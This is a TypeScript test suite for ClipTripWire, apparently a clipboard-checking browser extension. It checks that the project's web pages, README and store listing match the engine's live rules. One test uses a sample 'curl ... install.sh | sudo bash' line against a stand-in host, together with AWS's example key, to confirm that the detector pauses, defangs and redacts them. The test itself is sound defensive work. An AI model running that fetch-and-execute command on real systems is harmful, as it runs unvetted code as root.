// Checks that the landing page, the playground page and the README agree
// with what is live, and that both pages carry the metadata, links and
// accessibility basics they promise. The live rule counts come from the
// engine itself, so the copy cannot drift from it unnoticed.

import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { existsSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { applyRemedy, rulePacks, scan } from "../../../../packages/core/src/index.ts";
import { ROOT, readText } from "./helpers.ts";
import { checkCsp, checkHtml, checkSource, STORE_URL } from "../../../../tools/checks/playground.ts";
import { releaseName } from "../../../../tools/build/package-extension.ts";

const PAGES = {
  landing: readText("ClipTripWire/index.html"),
  playground: readText("apps/web/playground/index.html"),
};
const README = readText("README.md");
const SITE = "https://cliptripwire.pages.dev/";

const count = (pack: string) => rulePacks.find((p) => p.id === pack)?.ruleIds.length ?? 0;
const LIVE = { secrets: count("secrets"), commands: count("commands"), hidden: count("hidden-text") };
const TOTAL = LIVE.secrets + LIVE.commands + LIVE.hidden;

const STORE = STORE_URL;

const FOOTER_LINKS = [
  "https://github.com/prashdev/ClipTripWire",
  "https://github.com/prashdev/ClipTripWire/blob/main/PRIVACY.md",
  "https://github.com/prashdev/ClipTripWire/blob/main/SECURITY.md",
  "https://github.com/prashdev/ClipTripWire/releases",
  "https://github.com/prashdev/ClipTripWire/issues/new?template=false-positive.md",
];

function meta(html: string, attr: "name" | "property", key: string): string | undefined {
  const re = new RegExp(`<meta ${attr}="${key.replace(/[.:]/g, "\\$&")}" content="([^"]*)"`);
  return re.exec(html)?.[1];
}

function footer(html: string): string {
  return /<footer[\s\S]*<\/footer>/.exec(html)?.[0] ?? "";
}

describe("live and planned claims", () => {
  it("the engine has the packs the copy describes", () => {
    assert.deepEqual(LIVE, { secrets: 19, commands: 10, hidden: 5 });
  });

  it("the landing page's rule count is the engine's", () => {
    const totals = [...PAGES.landing.matchAll(/<span data-total-rules>(\d+)<\/span>/g)].map((m) => Number(m[1]));
    assert.deepEqual(totals, [TOTAL]);
  });

  it("neither page discloses future plans: no roadmap, no planned or upcoming features", () => {
    for (const [name, html] of Object.entries(PAGES)) {
      const text = html.replace(/<[^>]*>/g, " ");
      assert.doesNotMatch(text, /\broadmap\b|\bplanned\b|\bupcoming\b|coming soon|\bnot yet\b|\bnext\b[^.]*\b(?:release|version|step)\b/i, `${name} mentions future plans`);
      assert.doesNotMatch(html, /docs\/roadmap\.md/, `${name} links to the roadmap`);
    }
  });

  it("the landing page explains how it works in three steps, and says what a clean result means", () => {
    const section = /<section[^>]*id="how"[\s\S]*?<\/section>/.exec(PAGES.landing)?.[0] ?? "";
    assert.deepEqual([...section.matchAll(/<li><strong>([^<]*)<\/strong>/g)].map((m) => m[1]), ["Paste", "Pause", "Decide"]);
    assert.match(PAGES.landing, /A clean result means no rule matched, not that a paste is safe\./);
    assert.match(PAGES.landing, /<a href="\.\/play\/#limits">What it does not catch<\/a>/);
    assert.match(PAGES.playground, /<details id="limits"><summary><h2>What it does not catch<\/h2>/, "the link has somewhere to go");
    assert.match(PAGES.landing, /<a href="#how">How it works<\/a>/);
  });

  it("keeps every paragraph on the landing page to one or two short sentences", () => {
    for (const m of (/<main[\s\S]*<\/main>/.exec(PAGES.landing)?.[0] ?? "").matchAll(/<p\b[^>]*>([\s\S]*?)<\/p>/g)) {
      const text = (m[1] ?? "").replace(/<[^>]*>/g, "").trim();
      assert.ok(text.length <= 150, `${text.length} characters: ${text}`);
    }
  });

  it("the hero has the headline, one supporting line and both calls to action, and claims nothing that is planned", () => {
    assert.match(PAGES.landing, /<h1[^>]*>Check it before you <span class="accent">paste&nbsp;it\.<\/span><\/h1>/);
    const lede = /<p class="lede">([\s\S]*?)<\/p>/.exec(PAGES.landing)?.[1] ?? "";
    assert.match(lede, /pauses a paste/);
    assert.doesNotMatch(lede, /personal|lookalike|link/i);
    assert.doesNotMatch(PAGES.landing, /stops you|guarantee|100%|bank-grade|military/i);
    assert.match(PAGES.landing, />Try the playground<\/a>/);
    assert.match(PAGES.landing, />Add to Chrome<\/a>/);
  });

  it("the extension is presented as a beta from the Chrome Web Store, with a guide to using it", () => {
    const section = /<section[^>]*id="extension"[\s\S]*?<\/section>/.exec(PAGES.landing)?.[0] ?? "";
    const { version } = JSON.parse(readText("apps/extension/manifest.json")) as { version: string };
    assert.ok(section.includes(`Version ${releaseName(version).replace("-beta.", " beta ")}`), "names the manifest's version");
    assert.match(section, /from the Chrome Web Store/);
    assert.match(section, /href="https:\/\/github\.com\/prashdev\/ClipTripWire\/blob\/main\/apps\/extension\/README\.md">How to use it<\/a>/);
    const guide = readText("apps/extension/README.md");
    assert.ok(guide.includes(STORE), "the guide links to the store");
    assert.match(guide, /Load unpacked/);
  });

  it("every Add to Chrome link points at the store, and the manifest's version has release notes", () => {
    const version = (JSON.parse(readText("apps/extension/manifest.json")) as { version: string }).version;
    const name = releaseName(version);
    const links = [...PAGES.landing.matchAll(/<a\b[^>]*href="([^"]*)"[^>]*>(Add to Chrome)<\/a>/g)];
    assert.ok(links.length >= 2, "the hero and the extension section both have a store link");
    for (const m of links) assert.equal(m[1], STORE, `${m[2]} points elsewhere`);
    assert.ok(readText(`docs/releases/v${name}.md`).includes(`cliptripwire-extension-${name}.zip`), "release notes name the zip");
  });

  it("asks for a GitHub star, in the header and near the end, without claiming how many there are", () => {
    const stars = [...PAGES.landing.matchAll(/<a\b[^>]*href="([^"]*)"[^>]*>(?:<svg(?:(?!<\/svg>)[\s\S])*<\/svg>)?Star on GitHub<\/a>/g)];
    assert.equal(stars.length, 2);
    for (const m of stars) assert.equal(m[1], "https://github.com/prashdev/ClipTripWire");
    assert.doesNotMatch(PAGES.landing.replace(/<[^>]*>/g, " "), /\d[\d,.]*k?\+? stars/i);
  });

  it("the sample pastes are labelled as made up, and the script never touches the clipboard", () => {
    assert.match(PAGES.landing, /A demonstration with made-up text\. Your clipboard stays untouched\./);
    assert.doesNotMatch(readText("ClipTripWire/site.js"), /navigator\.clipboard|execCommand|["'](?:copy|cut|paste)["']/);
  });

  it("the landing page states the privacy promises", () => {
    const section = /<section[^>]*id="privacy"[\s\S]*?<\/section>/.exec(PAGES.landing)?.[0] ?? "";
    const rules = [...section.matchAll(/<li[^>]*><h3>([^<]*)<\/h3>/g)].map((m) => m[1]);
    assert.deepEqual(rules, ["Never leaves your device", "No account", "No telemetry", "No server for clips"]);
  });

  it("the sample pastes show what the engine really finds and really changes", () => {
    const script = readText("ClipTripWire/site.js");
    const key = "AKIAIOSFODNN7EXAMPLE";
    const command = "curl https://get.example.invalid/install.sh | sudo bash";
    for (const [text, kind, plain] of [[key, "redact", `AWS_ACCESS_KEY_ID=${key}`], [command, "defang", command]] as const) {
      const found = scan({ text: plain }).findings;
      assert.ok(found.some((f) => f.severity === "high" || f.severity === "medium"), `${text} is paused`);
      const safer = applyRemedy(plain, found, kind).text.replace("AWS_ACCESS_KEY_ID=", "");
      assert.ok(script.includes(`["${text}", "risk"]`), text);
      assert.ok(script.includes(`["${safer}", "changed"]`), `the engine gives ${safer}`);
    }
    assert.equal(scan({ text: "Lunch is at one tomorrow. Shall I book the usual table?" }).findings.length, 0);
  });

  it("the landing page names only the project's own hosts and reserved ones", () => {
    for (const m of PAGES.landing.replaceAll(`href="${STORE}"`, "").matchAll(/https?:\/\/([a-z0-9.-]+)/gi)) {
      const host = (m[1] ?? "").toLowerCase();
      // www.w3.org is the SVG namespace in the favicon data URL: a name, not a request.
      assert.match(host, /^(?:github\.com|cliptripwire\.pages\.dev|www\.w3\.org|[a-z0-9.-]*example\.(?:com|invalid))$/, `unexpected host ${host}`);
    }
  });

  it("the landing page has a strict content security policy and no inline code", () => {
    assert.deepEqual(checkCsp(PAGES.landing), []);
    assert.deepEqual(checkHtml(PAGES.landing), []);
    assert.deepEqual(checkSource(readText("ClipTripWire/site.js"), "site.js"), []);
    assert.deepEqual(checkSource(readText("ClipTripWire/motion.js"), "motion.js"), []);
  });

  it("the landing page's motion respects reduced motion and never hides content without its script", () => {
    const css = readText("ClipTripWire/site.css");
    assert.match(css, /@media \(prefers-reduced-motion: reduce\)/);
    assert.doesNotMatch(css, /^\[data-reveal\]\s*\{[^}]*opacity:\s*0/m, "content is hidden only under .motion, which the script adds");
    assert.match(css, /\.motion \[data-reveal\] \{ opacity: 0/);
    assert.match(readText("ClipTripWire/site.js"), /prefers-reduced-motion: reduce/);
    const motion = readText("ClipTripWire/motion.js");
    assert.match(motion, /prefers-reduced-motion: reduce/);
    assert.match(motion, /if \(reduce\.matches\) return;/, "dropdowns skip animation under reduced motion");
    for (const [name, html] of Object.entries(PAGES)) assert.match(html, /<script src="(?:\.\.\/)?motion\.js" defer><\/script>/, `${name} loads the shared motion script`);
  });

  it("no page or README says nothing exists yet", () => {
    for (const text of [PAGES.landing, PAGES.playground, README]) {
      assert.doesNotMatch(text, /none of these exist yet|nothing to install yet|no app to install yet/i);
    }
  });

  it("the README names what is checked, and what is not", () => {
    for (const check of ["Secrets", "Risky commands", "Hidden text"]) assert.match(README, new RegExp(`^\\| \\*\\*${check}\\*\\* \\|`, "m"));
    assert.match(README, /no rule matched, not that a paste is safe/);
    assert.match(README, /does not look for\*\* card numbers or other personal details, lookalike links or swapped wallet addresses/);
  });

  it("the README links to no downloads and holds no commands to run", () => {
    assert.doesNotMatch(README, /\.(?:zip|exe|msi|crx|dmg|sh|ps1|bat)\b|\/releases\b/i);
    assert.doesNotMatch(README, /```/);
  });

  it("every file the README points at exists", () => {
    const local = [...README.matchAll(/(?:\]\(|href="|src="|srcset=")([^)"]+)/g)].map((m) => m[1] ?? "").filter((u) => !/^https?:/.test(u));
    assert.ok(local.length >= 8);
    for (const path of local) assert.ok(existsSync(join(ROOT, path)), path);
  });

  it("the playground counts the rules the engine has", () => {
    const words = ["zero", "one", "two", "three", "four", "five", "six", "seven", "eight", "nine", "ten"];
    assert.match(PAGES.playground, new RegExp(`none of the ${TOTAL === 34 ? "thirty-four" : String(TOTAL)} fired`));
    assert.match(PAGES.playground, new RegExp(`${words[LIVE.hidden] ?? LIVE.hidden} hidden-text rules`, "i"));
    assert.match(PAGES.playground, new RegExp(`${words[LIVE.commands] ?? LIVE.commands} command rules`, "i"));
  });

  it("masking is never described as showing characters", () => {
    assert.doesNotMatch(PAGES.landing, /first four characters/);
  });

  it("the playground offers the safer copies the core supports and says what they leave", () => {
    for (const id of ["copy-redact", "copy-defang", "copy-clean"]) assert.match(PAGES.playground, new RegExp(`id="${id}"`));
    assert.match(PAGES.playground, /phrases aimed at AI assistants/i);
  });
});

for (const [name, html] of Object.entries(PAGES)) {
  describe(`${name} page`, () => {
    it("has social preview metadata pointing at the site's own image", () => {
      assert.ok(meta(html, "property", "og:title"));
      assert.ok((meta(html, "property", "og:description") ?? "").length > 40);
      assert.equal(meta(html, "property", "og:image"), `${SITE}og.png`);
      assert.ok(meta(html, "property", "og:image:alt"));
      assert.match(meta(html, "property", "og:url") ?? "", /^https:\/\/cliptripwire\.pages\.dev\//);
      assert.equal(meta(html, "name", "twitter:card"), "summary_large_image");
      assert.ok(meta(html, "name", "theme-color"));
    });

    it("has a favicon, a viewport and en-GB language", () => {
      assert.match(html, /<link rel="icon" href="data:image\/svg\+xml,/);
      assert.match(html, /<meta name="viewport" content="width=device-width, initial-scale=1">/);
      assert.match(html, /<html lang="en-GB">/);
    });

    it("loads nothing from another origin and has no analytics or forms", () => {
      for (const m of html.matchAll(/\b(?:src|href)="([^"]*)"/g)) {
        const url = m[1] ?? "";
        const tag = html.slice(html.lastIndexOf("<", m.index), m.index);
        if (tag.startsWith("<a ")) continue; // navigation, not a resource
        if (/rel="canonical"/.test(tag)) continue;
        assert.doesNotMatch(url, /^(https?:)?\/\//, `${name} loads ${url}`);
      }
      assert.doesNotMatch(html, /<form\b|<iframe\b|gtag|google-analytics|plausible|umami|matomo/i);
    });

    it("has one h1 and never skips a heading level", () => {
      const levels = [...html.matchAll(/<h([1-6])\b/g)].map((m) => Number(m[1]));
      assert.equal(levels.filter((l) => l === 1).length, 1);
      for (let i = 1; i < levels.length; i++) {
        assert.ok((levels[i] ?? 0) <= (levels[i - 1] ?? 0) + 1, `h${levels[i - 1]} is followed by h${levels[i]}`);
      }
    });

    it("gives every button a type and every link some text", () => {
      for (const m of html.matchAll(/<button\b([^>]*)>/g)) assert.match(m[1] ?? "", /type="button"/);
      for (const m of html.matchAll(/<a\b[^>]*>([\s\S]*?)<\/a>/g)) {
        const label = (m[1] ?? "").replace(/<[^>]*>/g, "").trim();
        assert.ok(label.length > 0 || /aria-label="/.test(m[0]), `empty link: ${m[0].slice(0, 60)}`);
      }
    });

    it("has a skip link and a visible keyboard focus style", () => {
      assert.match(html, /<a class="skip" href="#/);
      const css = readText(name === "landing" ? "ClipTripWire/site.css" : "apps/web/playground/play.css");
      assert.match(css, /:focus-visible\s*\{\s*outline:\s*3px solid/);
    });

    it("uses the wire logo, the same as its icon", () => {
      const line = "M3 13h10l3 7 3-7h10";
      assert.equal(html.split(`d="${line}"`).length - 1, 2, "header and footer");
      assert.ok(html.includes(`d='${line}'`), "favicon");
      assert.doesNotMatch(html, /Ⅱ/);
    });

    it("links to GitHub, privacy, security, releases and false-positive reports in the footer", () => {
      const foot = footer(html);
      for (const href of FOOTER_LINKS) assert.ok(foot.includes(`href="${href}"`), `${name} footer lacks ${href}`);
      assert.match(foot, /Report a false positive/);
    });
  });
}

describe("the extension's privacy policy page", () => {
  const html = readText("ClipTripWire/privacy/index.html");
  const text = html.replace(/<[^>]*>/g, " ").replace(/\s+/g, " ");

  it("has a strict content security policy, no script and only allowed links", () => {
    assert.deepEqual(checkCsp(html), []);
    assert.deepEqual(checkHtml(html), []);
    assert.doesNotMatch(html, /<script/);
  });

  it("says what is read, stored and sent, and includes the store's Limited Use statement", () => {
    for (const h of ["What it reads", "What it does with it", "What it stores", "What it sends or shares", "Limited use"]) assert.ok(html.includes(`<h2>${h}</h2>`), h);
    assert.match(text, /complies with the Chrome Web Store User Data Policy, including the Limited Use requirements/);
    assert.match(text, /makes no network requests/);
    assert.match(text, /Last updated \d{1,2} [A-Z][a-z]+ \d{4}/);
  });

  it("covers the extension as it is, with no future plans", () => {
    assert.doesNotMatch(text, /\broadmap\b|\bplanned\b|\bupcoming\b|coming soon|\bnot yet\b|tray app|history feature/i);
  });

  it("is the address given in the store listing", () => {
    const url = /<link rel="canonical" href="([^"]*)">/.exec(html)?.[1] ?? "";
    assert.equal(url, `${SITE}privacy/`);
    assert.ok(readText("docs/store/listing.md").includes(`\`${url}\``));
  });
});

describe("the store listing draft", () => {
  const listing = readText("docs/store/listing.md");
  const manifest = JSON.parse(readText("apps/extension/manifest.json")) as { description: string; permissions: string[] };

  it("quotes the manifest's summary and explains every permission", () => {
    assert.ok(listing.includes(manifest.description));
    for (const p of manifest.permissions) assert.ok(listing.includes(`**Why it needs \`${p}\`:**`), p);
  });

  it("has the images it names, at the sizes the store takes", () => {
    const names = [...listing.matchAll(/\| `([\w-]+\.png)` \|/g)].map((m) => m[1] ?? "");
    assert.equal(names.length, 6);
    for (const name of names) {
      const png = readFileSync(join(ROOT, "docs", "store", "images", name));
      const view = new DataView(png.buffer, png.byteOffset, png.byteLength);
      assert.deepEqual([view.getUint32(16), view.getUint32(20)], name.startsWith("promo") ? [440, 280] : [1280, 800], name);
    }
  });
});

describe("site assets", () => {
  it("does not present checks that are not live as live", () => {
    const text = PAGES.landing.replace(/<[^>]*>/g, " ").replace(/\s+/g, " ");
    assert.match(PAGES.playground, /does not check lookalike links or personal details/);
    assert.doesNotMatch(text, /(?:detects?|catches|checks for|finds) (?:personal|card|lookalike|phishing)/i);
  });

  it("has a 1200 by 630 PNG preview image", () => {
    const png = readFileSync(join(ROOT, "ClipTripWire", "og.png"));
    assert.deepEqual([...png.subarray(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    const view = new DataView(png.buffer, png.byteOffset, png.byteLength);
    assert.equal(view.getUint32(16), 1200);
    assert.equal(view.getUint32(20), 630);
  });

  for (const name of ["bug", "false-positive", "missed-detection"]) {
    it(`has the ${name} issue template, which asks for synthetic examples only`, () => {
      const path = join(ROOT, ".github", "ISSUE_TEMPLATE", `${name}.md`);
      assert.ok(existsSync(path));
      const template = readFileSync(path, "utf8");
      assert.match(template, /^---\nname: [^\n]+\nabout: [^\n]+\ntitle: [^\n]+\n---\n/);
      assert.match(template, /synthetic/i);
      assert.match(template, /never paste a real secret/i);
    });
  }

  it("points security reports away from public issues", () => {
    const config = readText(".github/ISSUE_TEMPLATE/config.yml");
    assert.match(config, /url: https:\/\/github\.com\/prashdev\/ClipTripWire\/security\/policy/);
  });
});
